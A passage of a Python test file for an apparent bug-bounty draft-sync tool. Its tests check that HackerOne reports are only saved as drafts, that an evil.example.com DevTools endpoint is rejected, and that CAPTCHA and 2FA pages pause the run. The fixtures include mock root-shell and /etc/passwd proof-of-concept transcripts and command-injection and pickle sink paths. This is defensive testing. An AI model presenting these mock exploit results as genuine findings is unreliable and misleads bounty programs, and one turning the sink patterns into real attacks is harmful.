from __future__ import annotations

import json
from pathlib import Path
import sys
import zipfile

import pytest

RFCHUNT_ROOT = Path(__file__).resolve().parent.parent
if str(RFCHUNT_ROOT) not in sys.path:
    sys.path.insert(0, str(RFCHUNT_ROOT))

from engine.hackerone_porter import HackerOneCampaign, HackerOneReportDraft, HackerOneTicketStore
from engine.portal_draft_sync import (
    BLOCKED_508128_INTENT_ID,
    PORTAL_DRAFTS_FETCH_URL,
    PORTAL_DRAFTS_URL,
    collect_eligible_portal_draft_candidates,
    save_portal_drafts_via_cdp,
)


def _make_zip(path: Path) -> Path:
    path.parent.mkdir(parents=True, exist_ok=True)
    with zipfile.ZipFile(path, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("README.md", "# Verification Archive\n")
        zf.writestr("report.md", "# Report\n")
        zf.writestr("source_evidence.txt", "Asset: src/auth.py:42\n")
        zf.writestr("verification_transcript.txt", "Static verified.\n")
        zf.writestr("remediation.md", "# Remediation\n")
        zf.writestr("metadata.json", '{"submission_allowed": false}\n')
    return path


def _make_staged_json(
    h1_dir: Path,
    filename: str,
    *,
    program_handle: str = "acme",
    report_id: str = "H1-ACME-12345678",
    title: str = "Improper authorization check in `verify_tenant`",
    asset: str = "src/auth.py:42",
    cwe: str = "CWE-639",
    vuln_info: str = "## Summary\nUntrusted `tenant_id` bypasses check in `verify_tenant`.",
    status: str = "staged_ready",
    poc_verified: bool = True,
    with_zip: bool = True,
    extra: dict | None = None,
) -> Path:
    h1_dir.mkdir(parents=True, exist_ok=True)
    jp = h1_dir / filename
    zip_path = ""
    if with_zip:
        zp = _make_zip(h1_dir / f"{jp.stem}_verification.zip")
        zip_path = str(zp)
    payload = {
        "status": status,
        "quality_gate_issues": [],
        "program_handle": program_handle,
        "submit_url": f"https://hackerone.com/{program_handle}/reports/new?type=team&report_type=vulnerability",
        "report_id": report_id,
        "asset": asset,
        "weakness_cwe": cwe,
        "severity_rating": "High",
        "title": title,
        "vulnerability_information": vuln_info,
        "impact": "Cross-tenant authorization bypass.",
        "poc_verified": poc_verified,
        "poc_verified_runtime": True,
        "has_independent_runtime_oracle": True,
        "epistemic_status": "PROVEN_RUNTIME",
        "evidence_lane": "VERIFIED_EXPLOIT",
        "poe_level": 3,
        "verification_backend": "docker",
        "poc_transcript": "HTTP/1.1 200 OK\nPASS: runtime exploit reproduced",
        "taint_path": "req.body.input -> verify_tenant(tenant_id)",
        "attacker_entry_point": "POST /api/resource req.body.input",
        "trust_boundary": "HTTP request -> tenant authorization check",
        "sink_expression": "verify_tenant(tenant_id)",
        "has_z3_sat_witness": True,
        "detected_by": ["semgrep", "bandit"],
        "structured_scope_id": 101,
        "eligible_for_submission": True,
        "attachment_zip_path": zip_path,
        "submission_allowed": False,
        "draft_only_hitl_enforced": True,
    }
    if extra:
        payload.update(extra)
    jp.write_text(json.dumps(payload, indent=2), encoding="utf-8")
    return jp


class _FakeLocator:
    def __init__(self, page: "_FakePage", selector: str) -> None:
        self.page = page
        self.selector = selector

    def _matches(self) -> list[dict]:
        return self.page._query_elements(self.selector)

    def count(self) -> int:
        return len(self._matches())

    @property
    def first(self) -> "_FakeElement":
        matches = self._matches()
        if not matches:
            raise AssertionError(f"No element for selector {self.selector!r}")
        return _FakeElement(self.page, self.selector, matches[0])

    def nth(self, idx: int) -> "_FakeElement":
        matches = self._matches()
        return _FakeElement(self.page, self.selector, matches[idx])


class _FakeElement:
    def __init__(self, page: "_FakePage", selector: str, meta: dict) -> None:
        self.page = page
        self.selector = selector
        self.meta = meta

    def fill(self, value: str) -> None:
        self.page.filled[self.selector] = value
        self.meta["value"] = value

    def click(self) -> None:
        self.page.clicks.append(self.meta.get("label") or self.meta.get("text") or self.selector)
        action = self.meta.get("on_click")
        if callable(action):
            action(self.page)

    def set_input_files(self, file_path: str) -> None:
        self.page.uploaded_files.append(file_path)
        fname = Path(file_path).name
        self.page.body_text += f"\nUploaded: {fname}"

    def inner_text(self) -> str:
        if self.selector == "body":
            return self.page.body_text
        return str(self.meta.get("text") or self.meta.get("label") or "")

    def get_attribute(self, name: str) -> str:
        return str(self.meta.get(name) or "")


class _FakePage:
    def __init__(self, routes: dict | None = None) -> None:
        self.routes = routes or {}
        self.url = "about:blank"
        self._title = "HackerOne"
        self.body_text = ""
        self.elements: dict[str, list[dict]] = {}
        self.bugs_json_payload: dict = {"bugs": []}
        self.visited_urls: list[str] = []
        self.filled: dict[str, str] = {}
        self.clicks: list[str] = []
        self.uploaded_files: list[str] = []

    def title(self) -> str:
        return self._title

    def goto(self, url: str, wait_until: str = "domcontentloaded", timeout: int = 30000) -> None:
        self.visited_urls.append(url)
        handler = self.routes.get(url)
        if handler is None and url == PORTAL_DRAFTS_FETCH_URL:
            handler = self.routes.get(PORTAL_DRAFTS_URL)
        if callable(handler):
            handler(self)
        elif isinstance(handler, dict):
            self.url = handler.get("url", url)
            self._title = handler.get("title", "HackerOne")
            self.body_text = handler.get("body", "")
            self.elements = dict(handler.get("elements", {}))
            if "bugs_json" in handler:
                self.bugs_json_payload = handler["bugs_json"]
        else:
            self.url = url

    def wait_for_timeout(self, ms: int) -> None:
        return None

    def locator(self, selector: str) -> _FakeLocator:
        return _FakeLocator(self, selector)

    def _query_elements(self, selector: str) -> list[dict]:
        if selector == "body":
            return [{"text": self.body_text}]
        return list(self.elements.get(selector, []))

    def evaluate(self, script: str, arg=None):
        if "bugs.json" in script:
            return self.bugs_json_payload
        return None


class _FakeContext:
    def __init__(self, page: _FakePage) -> None:
        self._page = page
        self.close_called = False
        self.new_page_calls = 0

    def new_page(self) -> _FakePage:
        self.new_page_calls += 1
        return self._page

    def close(self) -> None:
        self.close_called = True
        raise AssertionError("context.close() MUST NEVER be called on shared browser.contexts[0]!")


class _FakeBrowser:
    def __init__(self, context: _FakeContext) -> None:
        self.contexts = [context]
        self.closed = False

    def new_context(self) -> _FakeContext:
        raise AssertionError("Must reuse browser.contexts[0] when available")

    def close(self) -> None:
        self.closed = True


class _FakeApiClient:
    has_credentials = True

    def __init__(self, *, scopes_by_program: dict, intents: list, intent_details: dict) -> None:
        self._scopes = scopes_by_program
        self._intents = intents
        self._intent_details = intent_details

    def get_program_scope(self, handle: str, *, eligible_only: bool = True, limit: int = 100):
        sc = list(self._scopes.get(handle, []))
        if eligible_only:
            sc = [s for s in sc if s.get("eligible_for_submission") is True]
        return sc[:limit]

    def list_report_intents(self, *, limit: int = 50, max_pages: int = 3):
        return list(self._intents)[:limit]

    def get_report_intent(self, intent_id: str):
        return self._intent_details[str(intent_id)]


def _standard_form_elements(saved_url: str, bugs_after: list[dict]) -> dict:
    def _on_save_draft(page: _FakePage) -> None:
        page.url = saved_url
        page.body_text += "\nDraft saved"
        page.bugs_json_payload = {"bugs": bugs_after}

    return {
        '[data-testid*="asset" i]': [{"label": "asset"}],
        '[role="option"]:has-text("https://github.com/acme/webapp")': [{"label": "opt-asset"}],
        '[data-testid*="weakness" i]': [{"label": "weakness"}],
        '[role="option"]:has-text("CWE-639")': [{"label": "opt-weakness"}],
        'button:has-text("High")': [{"label": "High"}],
        'input[name*="title"]': [{"label": "title"}],
        'textarea[name*="vulnerability_information"]': [{"label": "vuln_info"}],
        'textarea[name*="impact"]': [{"label": "impact"}],
        'input[type="file"]': [{"label": "file"}],
        'button:has-text("Save draft")': [{"text": "Save draft", "on_click": _on_save_draft}],
        'button:has-text("Submit report")': [{"text": "Submit report"}],
    }


def test_hitl_submit_flags_rejected_and_explicit_false_allowed(tmp_path: Path) -> None:
    with pytest.raises(PermissionError, match="Draft-Only HITL Law"):
        save_portal_drafts_via_cdp(reports_dir=tmp_path, dry_run=True, auto_submit=True)
    with pytest.raises(PermissionError, match="Draft-Only HITL Law"):
        save_portal_drafts_via_cdp(reports_dir=tmp_path, dry_run=True, auto_submit="true")
    with pytest.raises(PermissionError, match="Draft-Only HITL Law"):
        save_portal_drafts_via_cdp(reports_dir=tmp_path, dry_run=True, confirm_submit=True)
    with pytest.raises(PermissionError, match="Draft-Only HITL Law"):
        save_portal_drafts_via_cdp(reports_dir=tmp_path, dry_run=True, submit_approved_draft=True)
    with pytest.raises(PermissionError, match="Draft-Only HITL Law"):
        save_portal_drafts_via_cdp(reports_dir=tmp_path, dry_run=True, submit_approved_draft=False)
    with pytest.raises(PermissionError, match="Draft-Only HITL Law"):
        save_portal_drafts_via_cdp(reports_dir=tmp_path, dry_run=True, action="submit_approved_draft")

    res = save_portal_drafts_via_cdp(
        reports_dir=tmp_path,
        dry_run=True,
        include_api_intents=False,
        auto_submit=False,
        confirm_submit=False,
    )
    assert res["status"] == "dry_run_planned"
    assert res["submission_allowed"] is False
    assert res["auto_submit_forbidden"] is True
    assert res["auto_submitted"] is False
    assert res["draft_only_hitl_enforced"] is True


def test_non_loopback_cdp_url_rejected(tmp_path: Path) -> None:
    with pytest.raises(PermissionError, match="non-loopback"):
        save_portal_drafts_via_cdp(
            reports_dir=tmp_path,
            cdp_url="http://192.168.1.50:9222",
            dry_run=True,
            include_api_intents=False,
        )
    with pytest.raises(PermissionError, match="non-loopback"):
        save_portal_drafts_via_cdp(
            reports_dir=tmp_path,
            cdp_url="https://evil.example.com:9222",
            dry_run=False,
            include_api_intents=False,
        )


@pytest.mark.parametrize(
    "gate_route",
    [
        {"url": "https://hackerone.com/users/sign_in", "body": "Sign in to HackerOne"},
        {"url": PORTAL_DRAFTS_URL, "body": "Verify you are human before continuing", "elements": {'iframe[src*="turnstile" i]': [{}]}},
        {"url": PORTAL_DRAFTS_URL, "body": "Enter Two-factor authentication code from your authenticator app"},
    ],
)
def test_hitl_gate_pauses_immediately_without_bypass(tmp_path: Path, gate_route: dict) -> None:
    page = _FakePage(routes={PORTAL_DRAFTS_URL: gate_route})
    ctx = _FakeContext(page)
    browser = _FakeBrowser(ctx)

    res = save_portal_drafts_via_cdp(
        reports_dir=tmp_path,
        include_api_intents=False,
        dry_run=False,
        cdp_connector=lambda _u: browser,
    )
    assert res["status"] == "paused_hitl"
    assert res["hitl_paused"] is True
    assert res["auto_submitted"] is False
    assert res["submission_allowed"] is False
    assert res["auto_submit_forbidden"] is True
    assert ctx.close_called is False


def test_508128_guardrail_skips_and_flags_advisory(tmp_path: Path) -> None:
    api = _FakeApiClient(
        scopes_by_program={
            "anthropic": [
                {
                    "id": 999,
                    "asset_identifier": "https://github.com/anthropics/claude-code",
                    "eligible_for_submission": True,
                }
            ]
        },
        intents=[{"id": BLOCKED_508128_INTENT_ID, "program_handle": "anthropic", "title": "DeepAudit httpx.post"}],
        intent_details={
            BLOCKED_508128_INTENT_ID: {
                "data": {
                    "id": BLOCKED_508128_INTENT_ID,
                    "type": "report-intent",
                    "attributes": {
                        "title": "DeepAudit source-to-sink taint flow into `httpx.post`",
                        "description": "RFCHUNT-SEC-001 def _graphql(self, query: str): httpx.post(self.graphql_url, json={'query': query})",
                        "severity_rating": "high",
                        "structured_scope_id": None,
                        "weakness_id": None,
                    },
                    "relationships": {
                        "program": {"data": {"attributes": {"handle": "anthropic"}}},
                        "report": {"data": None},
                    },
                }
            }
        },
    )

    res = save_portal_drafts_via_cdp(
        reports_dir=tmp_path,
        include_api_intents=True,
        api_client=api,
        dry_run=True,
    )
    assert res["planned_count"] == 0
    assert res["auto_submit_forbidden"] is True
    assert "508128" in res["blocked_508128_advisory"]
    assert "not submit" in res["blocked_508128_advisory"].lower()
    flagged = [r for r in res["results"] if r.get("id") == BLOCKED_508128_INTENT_ID]
    assert len(flagged) == 1
    assert flagged[0]["status"] == "skipped_508128_guardrail"
    assert flagged[0]["auto_submit_forbidden"] is True


def test_hai_redirect_and_full_draft_save_with_immediate_persistence(tmp_path: Path) -> None:
    h1_dir = tmp_path / "hackerone"
    jp = _make_staged_json(
        h1_dir,
        "acme_auth.json",
        program_handle="acme",
        report_id="H1-ACME-12345678",
        title="Authorization bypass in `verify_tenant`",
        asset="src/auth.py:42",
        extra={
            "structured_scope_asset": "https://github.com/acme/webapp",
            "structured_scope_id": 101,
            "weakness_id": 55,
            "github_url": "https://github.com/acme/webapp",
        },
    )

    db_path = h1_dir / "hackerone_tickets.db"
    store = HackerOneTicketStore(db_path)
    draft_obj = HackerOneReportDraft(
        draft_id="H1-ACME-12345678",
        fingerprint="1234567890abcdef",
        program_handle="acme",
        title="Authorization bypass in `verify_tenant`",
        weakness_cwe="CWE-639",
        severity_rating="high",
        epistemic_status="PROVEN_RUNTIME",
        evidence_lane="VERIFIED_EXPLOIT",
        poe_level=3,
        poc_verified_runtime=True,
        verification_backend="docker",
        poc_transcript="HTTP/1.1 200 OK\nPASS: runtime exploit reproduced",
        taint_path="req.body.tenant_id -> verify_tenant(tenant_id)",
        asset_identifier="src/auth.py:42",
        scope_match_status="in_scope",
        source_rule_id="ACME-AUTH-01",
        source_scanner="semgrep",
        vulnerability_information="## Summary\nUntrusted req.body.tenant_id bypasses verify_tenant.",
        impact="Cross-tenant read.",
        submit_url="https://hackerone.com/acme/reports/new?type=team&report_type=vulnerability",
    )
    store.upsert_draft(draft_obj, state="ready_to_submit")

    new_url = "https://hackerone.com/acme/reports/new?type=team&report_type=vulnerability"
    saved_report_url = "https://hackerone.com/reports/900111"
    bugs_after = [
        {
            "id": "900111",
            "title": "Authorization bypass in `verify_tenant`",
            "program_handle": "acme",
            "state": "Draft",
            "substate": "editing",
        }
    ]
    classic_elements = _standard_form_elements(saved_report_url, bugs_after)

    def _on_click_classic(page: _FakePage) -> None:
        page.url = new_url
        page.body_text = "Classic report editor"
        page.elements = classic_elements

    routes = {
        PORTAL_DRAFTS_URL: {
            "url": PORTAL_DRAFTS_URL,
            "body": "My Drafts",
        },
        new_url: {
            "url": "https://hackerone.com/hai/report_assistant?v2=1",
            "body": "Hai Report Assistant - Submit without Report Assistant",
            "elements": {
                'button:has-text("Submit without Report Assistant")': [
                    {"text": "Submit without Report Assistant", "on_click": _on_click_classic}
                ]
            },
        },
    }
    page = _FakePage(routes=routes)
    ctx = _FakeContext(page)
    browser = _FakeBrowser(ctx)

    res = save_portal_drafts_via_cdp(
        program_handle="acme",
        reports_dir=tmp_path,
        include_api_intents=False,
        dry_run=False,
        verify_in_portal=True,
        cdp_connector=lambda _u: browser,
    )

    assert res["status"] == "completed"
    assert res["saved_count"] == 1
    assert res["auto_submitted"] is False
    assert res["submission_allowed"] is False
    assert res["auto_submit_forbidden"] is True
    assert res["draft_only_hitl_enforced"] is True
    assert ctx.close_called is False

    # Hai redirect clicked and Save draft clicked; Submit report NEVER clicked
    assert "Submit without Report Assistant" in page.clicks
    assert "Save draft" in page.clicks
    assert "Submit report" not in page.clicks
    assert len(page.uploaded_files) == 1
    assert page.uploaded_files[0].endswith("acme_auth_verification.zip")

    saved_item = res["results"][0]
    assert saved_item["saved"] is True
    assert saved_item["portal_verified"] is True
    assert saved_item["remote_report_id"] == "900111"
    assert saved_item["portal_draft_url"] == "https://hackerone.com/reports/900111"
    assert set(["asset", "weakness", "severity", "title", "vulnerability_information", "impact", "attachment"]).issubset(
        set(saved_item["filled_fields"])
    )

    # Immediate crash-safe persistence in SQLite + staged JSON
    updated_ticket = store.get_ticket("H1-ACME-12345678")
    assert updated_ticket is not None
    assert updated_ticket["state"] == "draft_saved_on_site"
    assert updated_ticket["site_draft_saved"] == 1
    assert updated_ticket["remote_report_id"] == "900111"

    updated_json = json.loads(jp.read_text(encoding="utf-8"))
    assert updated_json["portal_draft_saved"] is True
    assert updated_json["portal_report_id"] == "900111"
    assert updated_json["portal_draft_url"] == "https://hackerone.com/reports/900111"


def test_immediate_persistence_survives_mid_loop_hitl_pause(tmp_path: Path) -> None:
    h1_dir = tmp_path / "hackerone"
    jp1 = _make_staged_json(
        h1_dir,
        "01_first.json",
        program_handle="acme",
        report_id="H1-ACME-11111111",
        title="First valid auth bypass in `check_token`",
        asset="src/token.py:12",
    )
    _make_staged_json(
        h1_dir,
        "02_second.json",
        program_handle="otherprog",
        report_id="H1-OTHER-22222222",
        title="Second SSRF in `fetch_webhook`",
        asset="src/webhook.py:25",
    )

    url1 = "https://hackerone.com/acme/reports/new?type=team&report_type=vulnerability"
    url2 = "https://hackerone.com/otherprog/reports/new?type=team&report_type=vulnerability"

    routes = {
        PORTAL_DRAFTS_URL: {"url": PORTAL_DRAFTS_URL, "body": "Drafts"},
        url1: {
            "url": url1,
            "body": "Report Form",
            "elements": _standard_form_elements(
                "https://hackerone.com/reports/777001",
                [{"id": "777001", "title": "First valid auth bypass in `check_token`", "substate": "editing"}],
            ),
        },
        url2: {
            "url": url2,
            "body": "Verify you are human (Turnstile)",
            "elements": {'iframe[src*="turnstile" i]': [{}]},
        },
    }
    page = _FakePage(routes=routes)
    ctx = _FakeContext(page)
    browser = _FakeBrowser(ctx)

    res = save_portal_drafts_via_cdp(
        reports_dir=tmp_path,
        include_api_intents=False,
        dry_run=False,
        cdp_connector=lambda _u: browser,
    )

    assert res["status"] == "paused_hitl"
    assert res["hitl_paused"] is True
    assert res["saved_count"] == 1
    persisted = json.loads(jp1.read_text(encoding="utf-8"))
    assert persisted["portal_draft_saved"] is True
    assert persisted["portal_report_id"] == "777001"


def test_noise_unsubstantiated_scope_and_cross_cycle_dedup(tmp_path: Path) -> None:
    repo = tmp_path / "repo"
    (repo / "src").mkdir(parents=True)
    doc_py = repo / "src" / "doc_only.py"
    doc_py.write_text('def f():\n    """\n    /var/run/docker.sock note\n    """\n    return 1\n', encoding="utf-8")
    ts_comment = repo / "src" / "comment_only.ts"
    ts_comment.write_text("// eval(userInput) old comment\nexport const ok = true;\n", encoding="utf-8")
    webhook_py = repo / "src" / "webhook.py"
    webhook_py.write_text(
        "\n" * 84
        + "def verify_webhook(req):\n"
        + "    sig = req.headers.get('X-Sig', '')\n"
        + "    payload = req.body\n"
        + "    return process_webhook(payload, sig)\n",
        encoding="utf-8",
    )

    h1_dir = tmp_path / "hackerone"
    # 1. Markdown noise
    _make_staged_json(h1_dir, "n1_readme.json", program_handle="acme", report_id="N1", asset="README.md:17")
    # 2. Unit test noise
    _make_staged_json(h1_dir, "n2_unit.json", program_handle="acme", report_id="N2", asset="ripple-plugin/unit-tests/common/certs.py:34")
    # 3. Python docstring-only noise
    _make_staged_json(h1_dir, "n3_docstr.json", program_handle="acme", report_id="N3", asset="src/doc_only.py:3")
    # 4. C-style comment-only noise
    _make_staged_json(h1_dir, "n4_ts.json", program_handle="acme", report_id="N4", asset="src/comment_only.ts:1")
    # 5. Unsubstantiated RFCHUNT-SEC-001 + httpx.post
    _make_staged_json(
        h1_dir,
        "u1_httpx.json",
        program_handle="acme",
        report_id="U1",
        asset="src/client.py:55",
        vuln_info="RFCHUNT-SEC-001\ndef _graphql(self, query: str):\n  httpx.post(self.graphql_url, json={'query': query})",
        extra={
            "detected_by": ["semgrep"],
            "poc_verified_runtime": False,
            "has_independent_runtime_oracle": False,
            "epistemic_status": "PROVEN_STATIC_INVARIANT",
            "evidence_lane": "DETERMINISTIC_STATIC",
            "poe_level": 1,
            "verification_backend": "static_local_check",
            "poc_transcript": "",
            "taint_path": "",
        },
    )
    # 6. Cross-cycle duplicate of a live portal draft (rephrased title, same asset+symbol/CWE)
    _make_staged_json(
        h1_dir,
        "d1_rephrased.json",
        program_handle="acme",
        report_id="D1",
        title="Rephrased authorization flaw inside verify_tenant",
        asset="src/auth.py:99",
        cwe="CWE-639",
    )
    # 7. Valid, novel, substantiated finding
    _make_staged_json(
        h1_dir,
        "z1_valid.json",
        program_handle="acme",
        report_id="Z1",
        title="Missing signature check in `verify_webhook`",
        asset="src/webhook.py:88",
        cwe="CWE-347",
    )

    live_drafts = [
        {
            "id": "888111",
            "program_handle": "acme",
            "title": "Tenant check bypass in `verify_tenant`",
            "asset_identifier": "src/auth.py",
            "weakness_cwe": "CWE-639",
            "state": "Draft",
            "substate": "editing",
        }
    ]

    res = collect_eligible_portal_draft_candidates(
        reports_dir=tmp_path,
        include_api_intents=False,
        live_portal_drafts=live_drafts,
        repo_root=repo,
        dry_run=True,
    )

    assert res["skipped_noise_count"] == 4
    assert res["skipped_unsubstantiated_count"] == 1
    assert res["skipped_duplicate_count"] == 1
    assert [c["candidate_id"] for c in res["candidates"]] == ["Z1"]


def test_api_report_intents_routing_and_fail_closed_scope(tmp_path: Path) -> None:
    api = _FakeApiClient(
        scopes_by_program={
            "acme": [
                {
                    "id": 10,
                    "asset_identifier": "https://github.com/acme/in-scope-repo",
                    "eligible_for_submission": True,
                },
                {
                    "id": 11,
                    "asset_identifier": "https://github.com/other-org/out-of-scope-repo",
                    "eligible_for_submission": False,
                },
            ]
        },
        intents=[
            {"id": "600001", "program_handle": "acme", "title": "In-scope intent with report id"},
            {"id": "600002", "program_handle": "acme", "title": "In-scope intent without report id"},
            {"id": "600003", "program_handle": "acme", "title": "Out-of-scope intent"},
        ],
        intent_details={
            "600001": {
                "data": {
                    "id": "600001",
                    "type": "report-intent",
                    "attributes": {
                        "title": "Command injection in `run_cli`",
                        "description": (
                            "Concrete command injection flaw in https://github.com/acme/in-scope-repo (`CWE-78`). "
                            "Untrusted req.body.cmd flows into subprocess.run(cmd, shell=True)."
                        ),
                        "severity_rating": "high",
                        "structured_scope_id": 10,
                        "weakness_id": 58,
                        "metadata": {
                            "has_deep_audit_evidence": True,
                            "poc_verified_runtime": True,
                            "has_independent_runtime_oracle": True,
                            "epistemic_status": "PROVEN_RUNTIME",
                            "poe_level": 3,
                            "verification_backend": "docker",
                            "poc_transcript": "HTTP/1.1 200 OK\nuid=0(root)\nPASS: command injection reproduced",
                            "taint_path": "req.body.cmd -> subprocess.run(cmd, shell=True)",
                        },
                    },
                    "relationships": {
                        "program": {"data": {"attributes": {"handle": "acme"}}},
                        "report": {"data": {"id": "4300001", "type": "report"}},
                    },
                }
            },
            "600002": {
                "data": {
                    "id": "600002",
                    "type": "report-intent",
                    "attributes": {
                        "title": "Path traversal in `extract_tar`",
                        "description": (
                            "Concrete path traversal flaw in https://github.com/acme/in-scope-repo (`CWE-22`). "
                            "Untrusted req.query.file flows into fs.readFileSync(path)."
                        ),
                        "severity_rating": "high",
                        "structured_scope_id": None,
                        "weakness_id": 19,
                        "metadata": {
                            "has_deep_audit_evidence": True,
                            "poc_verified_runtime": True,
                            "has_independent_runtime_oracle": True,
                            "epistemic_status": "PROVEN_RUNTIME",
                            "poe_level": 3,
                            "verification_backend": "docker",
                            "poc_transcript": "HTTP/1.1 200 OK\nroot:x:0:0\nPASS: path traversal reproduced",
                            "taint_path": "req.query.file -> fs.readFileSync(path)",
                        },
                    },
                    "relationships": {
                        "program": {"data": {"attributes": {"handle": "acme"}}},
                        "report": {"data": None},
                    },
                }
            },
            "600003": {
                "data": {
                    "id": "600003",
                    "type": "report-intent",
                    "attributes": {
                        "title": "Issue in out-of-scope repo",
                        "description": "Applies to https://github.com/other-org/out-of-scope-repo",
                        "severity_rating": "high",
                        "structured_scope_id": 11,
                    },
                    "relationships": {
                        "program": {"data": {"attributes": {"handle": "acme"}}},
                        "report": {"data": None},
                    },
                }
            },
        },
    )

    res = collect_eligible_portal_draft_candidates(
        reports_dir=tmp_path,
        include_api_intents=True,
        api_client=api,
        dry_run=False,
    )
    assert res["skipped_ineligible_scope_count"] == 1
    assert len(res["candidates"]) == 2
    by_id = {c["candidate_id"]: c for c in res["candidates"]}
    assert by_id["intent:600001"]["target_url"] == "https://hackerone.com/reports/4300001"
    assert by_id["intent:600002"]["target_url"] == "https://hackerone.com/acme/reports/new?type=team&report_type=vulnerability"
    assert by_id["intent:600002"]["structured_scope_id"] == 10
    assert Path(by_id["intent:600001"]["attachment_zip_path"]).is_file()
    assert Path(by_id["intent:600002"]["attachment_zip_path"]).is_file()



def test_ticket_store_source_and_blocked_states_dedup(tmp_path: Path) -> None:
    h1_dir = tmp_path / "hackerone"
    db_path = h1_dir / "hackerone_tickets.db"
    store = HackerOneTicketStore(db_path)

    # 1. Blocked state (already saved on site)
    d_saved = HackerOneReportDraft(
        draft_id="H1-ACME-ALREADY1",
        fingerprint="aaaa1111bbbb2222",
        program_handle="acme",
        title="SSRF in `proxy_fetch`",
        weakness_cwe="CWE-918",
        severity_rating="high",
        epistemic_status="PROVEN_STATIC_INVARIANT",
        evidence_lane="DETERMINISTIC_STATIC",
        poe_level=1,
        asset_identifier="src/proxy.py:10",
        scope_match_status="in_scope",
        source_rule_id="ACME-SSRF-01",
        source_scanner="semgrep",
        vulnerability_information="## Summary\nSSRF.",
        impact="Internal metadata read.",
        submit_url="https://hackerone.com/acme/reports/new",
        site_draft_saved=True,
    )
    store.upsert_draft(d_saved, state="draft_saved_on_site", remote_report_id="910001")

    # 2. Rephrased duplicate ticket on same (program, file, CWE/symbol)
    md_dup = h1_dir / "dup0002.md"
    md_dup.parent.mkdir(parents=True, exist_ok=True)
    md_dup.write_text("## Summary\nSSRF variant in https://github.com/acme/webapp.", encoding="utf-8")
    d_dup = HackerOneReportDraft(
        draft_id="H1-ACME-DUP00002",
        fingerprint="cccc3333dddd4444",
        program_handle="acme",
        title="Unvalidated URL fetch inside proxy_fetch",
        weakness_cwe="CWE-918",
        severity_rating="high",
        epistemic_status="PROVEN_STATIC_INVARIANT",
        evidence_lane="DETERMINISTIC_STATIC",
        poe_level=1,
        asset_identifier="src/proxy.py:42",
        scope_match_status="in_scope",
        source_rule_id="ACME-SSRF-02",
        source_scanner="semgrep, bandit",
        vulnerability_information="## Summary\nSSRF variant in https://github.com/acme/webapp.",
        impact="Internal metadata read.",
        submit_url="https://hackerone.com/acme/reports/new",
        markdown_path=str(md_dup),
    )
    store.upsert_draft(d_dup, state="ready_to_submit")

    # 3. Novel draft_local ticket
    md_ok = h1_dir / "novel003.md"
    md_ok.parent.mkdir(parents=True, exist_ok=True)
    md_ok.write_text("## Summary\nUnsafe pickle.loads of req.body.payload in https://github.com/acme/webapp.", encoding="utf-8")
    b_ok = h1_dir / "novel003_bundle.json"
    b_ok.write_text(
        json.dumps(
            {
                "has_z3_sat_witness": True,
                "poe_level": 3,
                "epistemic_status": "PROVEN_RUNTIME",
                "poc_verified_runtime": True,
                "has_independent_runtime_oracle": True,
                "verification_backend": "docker",
                "poc_transcript": "HTTP/1.1 200 OK\nuid=0(root)\nPASS: pickle RCE reproduced",
                "taint_path": "req.body.payload -> pickle.loads(payload)",
            }
        ),
        encoding="utf-8",
    )
    d_ok = HackerOneReportDraft(
        draft_id="H1-ACME-NOVEL003",
        fingerprint="eeee5555ffff6666",
        program_handle="acme",
        title="Deserialization RCE in `load_payload`",
        weakness_cwe="CWE-502",
        severity_rating="critical",
        epistemic_status="PROVEN_RUNTIME",
        evidence_lane="VERIFIED_EXPLOIT",
        poe_level=3,
        poc_verified_runtime=True,
        verification_backend="docker",
        poc_transcript="HTTP/1.1 200 OK\nuid=0(root)\nPASS: pickle RCE reproduced",
        taint_path="req.body.payload -> pickle.loads(payload)",
        asset_identifier="src/loader.py:77",
        scope_match_status="in_scope",
        source_rule_id="ACME-DESER-01",
        source_scanner="semgrep, bandit",
        vulnerability_information="## Summary\nUnsafe pickle.loads of req.body.payload in https://github.com/acme/webapp.",
        impact="RCE.",
        submit_url="https://hackerone.com/acme/reports/new",
        markdown_path=str(md_ok),
    )
    store.upsert_draft(d_ok, state="draft_local", bundle_path=str(b_ok))

    api = _FakeApiClient(
        scopes_by_program={
            "acme": [
                {
                    "id": 10,
                    "asset_identifier": "https://github.com/acme/webapp",
                    "eligible_for_submission": True,
                }
            ]
        },
        intents=[],
        intent_details={},
    )

    res = collect_eligible_portal_draft_candidates(
        program_handle="acme",
        reports_dir=tmp_path,
        include_api_intents=False,
        api_client=api,
        dry_run=False,
    )
    assert res["skipped_duplicate_count"] == 1
    assert [c["candidate_id"] for c in res["candidates"]] == ["H1-ACME-NOVEL003"]
    assert Path(res["candidates"][0]["attachment_zip_path"]).is_file()


def test_cdp_unreachable_returns_structured_status(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr("engine.portal_draft_sync._probe_cdp_version", lambda _url, timeout=1.5: None)
    res = save_portal_drafts_via_cdp(
        reports_dir=tmp_path,
        cdp_url="http://127.0.0.1:9222",
        include_api_intents=False,
        dry_run=False,
    )
    assert res["status"] == "cdp_unreachable"
    assert res["saved_count"] == 0
    assert res["auto_submitted"] is False
    assert res["submission_allowed"] is False
    assert res["auto_submit_forbidden"] is True
    assert res["draft_only_hitl_enforced"] is True


def test_second_cycle_skips_already_saved_portal_draft(tmp_path: Path) -> None:
    h1_dir = tmp_path / "hackerone"
    _make_staged_json(
        h1_dir,
        "already_saved.json",
        program_handle="acme",
        report_id="H1-ACME-SAVED1",
        extra={
            "portal_draft_saved": True,
            "portal_report_id": "999888",
            "portal_draft_url": "https://hackerone.com/reports/999888",
        },
    )
    res = collect_eligible_portal_draft_candidates(
        reports_dir=tmp_path,
        include_api_intents=False,
        dry_run=True,
    )
    assert res["candidates"] == []
    assert res["skipped_duplicate_count"] == 1



def test_verification_zip_manifest_injected_for_all_three_sources(tmp_path: Path) -> None:
    h1_dir = tmp_path / "hackerone"
    _make_staged_json(
        h1_dir,
        "staged_one.json",
        program_handle="acme",
        report_id="H1-ACME-ZIP0001",
        title="Path traversal in `read_blob`",
        asset="src/blob.py:12",
        cwe="CWE-22",
        vuln_info="## Summary\nRaw path traversal without manifest.",
        extra={
            "structured_scope_id": 10,
            "structured_scope_asset": "https://github.com/acme/webapp",
            "github_url": "https://github.com/acme/webapp",
        },
    )

    db_path = h1_dir / "hackerone_tickets.db"
    store = HackerOneTicketStore(db_path)
    md_zip2 = h1_dir / "zip0002.md"
    md_zip2.write_text("## Summary\nSSRF via req.body.url without manifest in https://github.com/acme/webapp.", encoding="utf-8")
    b_zip2 = h1_dir / "zip0002_bundle.json"
    b_zip2.write_text(
